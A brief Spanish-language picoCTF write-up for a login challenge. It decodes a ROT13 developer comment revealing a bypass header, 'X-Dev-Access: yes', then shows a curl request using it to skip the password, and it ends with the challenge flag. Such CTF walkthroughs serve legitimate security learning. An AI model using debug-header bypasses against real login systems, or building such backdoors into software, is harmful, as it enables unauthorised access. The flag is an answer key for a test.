Bueno arrancamos con un login basico, nos dan un email ctf-player@picoctf.org para logearnos pero no nos dan la pass y nos dan la pista de que parece que el desarrollador dejo una pista.

Si miramos el codigo fuente veremos un comentario
```
<!-- ABGR: Wnpx - grzcbenel olcnff: hfr urnqre "K-Qri-Npprff: lrf" -->
```

Parece algo con rotacion de letras. Si buscamos el convertor rot13 y convertimos (rot 13 -> se rotan 13 letras hacia la derecha, es decir a = n) a rot13 por ser la mas famosa (podemos ir iterando a prueba y error con distintas rotaciones) vemos que dice 

```
 NOTE: Jack - temporary bypass: use header "X-Dev-Access: yes"
```
por ende podemos usar ese header para bypassear la password

con el siguiente curl obtenemos 
```
curl --location 'http://amiable-citadel.picoctf.net:55144/login' \
--header 'X-Dev-Access: yes' \
--header 'Content-Type: application/json' \
--data-raw '{
    "email": "ctf-player@picoctf.org",
    "password": "asd"
}'
```

**picoCTF{brut4_f0rc4_0d39383f}**

